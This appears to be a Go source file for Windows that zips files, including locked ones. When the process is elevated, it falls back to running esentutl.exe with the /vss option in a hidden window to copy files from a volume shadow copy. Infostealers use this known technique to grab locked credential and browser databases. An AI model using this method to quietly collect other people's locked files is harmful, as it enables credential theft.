//go:build windows

package main

import (
	"archive/zip"
	"context"
	"errors"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"runtime/debug"
	"strconv"
	"syscall"
	"time"
	"unsafe"
)

func zipLocked(zw *zip.Writer, rel, path string) bool {
	if zipMapped(zw, rel, path) == nil {
		return true
	}
	if !isElevated() {
		return false
	}
	tmp := filepath.Join(filesDir, "vss-"+strconv.FormatInt(time.Now().UnixNano(), 36))
	defer os.Remove(tmp)
	ctx, cancel := context.WithTimeout(context.Background(), 3*time.Minute)
	defer cancel()
	c := exec.CommandContext(ctx, sys32("esentutl.exe"), "/y", path, "/vss", "/d", tmp)
	hideCmd(c)
	if c.Run() != nil {
		return false
	}
	f, err := os.Open(tmp)
	if err != nil {
		return false
	}
	defer f.Close()
	w, err := zw.Create(filepath.ToSlash(rel))
	if err != nil {
		return false
	}
	_, err = io.Copy(w, f)
	return err == nil
}

func zipMapped(zw *zip.Writer, rel, path string) (err error) {
	p, err := syscall.UTF16PtrFromString(path)
	if err != nil {
		return err
	}
	h, err := syscall.CreateFile(p, syscall.GENERIC_READ, syscall.FILE_SHARE_READ|syscall.FILE_SHARE_WRITE|syscall.FILE_SHARE_DELETE,
		nil, syscall.OPEN_EXISTING, syscall.FILE_ATTRIBUTE_NORMAL, 0)
	if err != nil {
		return err
	}
	defer syscall.CloseHandle(h)
	var fi syscall.ByHandleFileInformation
	if err := syscall.GetFileInformationByHandle(h, &fi); err != nil {
		return err
	}
	size := int64(fi.FileSizeHigh)<<32 | int64(fi.FileSizeLow)
	if size == 0 {
		_, err := zw.Create(filepath.ToSlash(rel))
		return err
	}
	m, err := syscall.CreateFileMapping(h, nil, syscall.PAGE_READONLY, 0, 0, nil)
	if err != nil {
		return err
	}
	defer syscall.CloseHandle(m)
	addr, err := syscall.MapViewOfFile(m, syscall.FILE_MAP_READ, 0, 0, 0)
	if err != nil {
		return err
	}
	defer syscall.UnmapViewOfFile(addr)
	defer debug.SetPanicOnFault(debug.SetPanicOnFault(true))
	defer func() {
		if recover() != nil {
			err = errors.New("the file changed while it was read")
		}
	}()
	view := *(*unsafe.Pointer)(unsafe.Pointer(&addr))
	data := unsafe.Slice((*byte)(view), size)
	var sum byte
	for i := int64(0); i < size; i += 4096 {
		sum ^= data[i]
	}
	_ = sum
	w, err := zw.Create(filepath.ToSlash(rel))
	if err != nil {
		return err
	}
	_, err = w.Write(data)
	return err
}
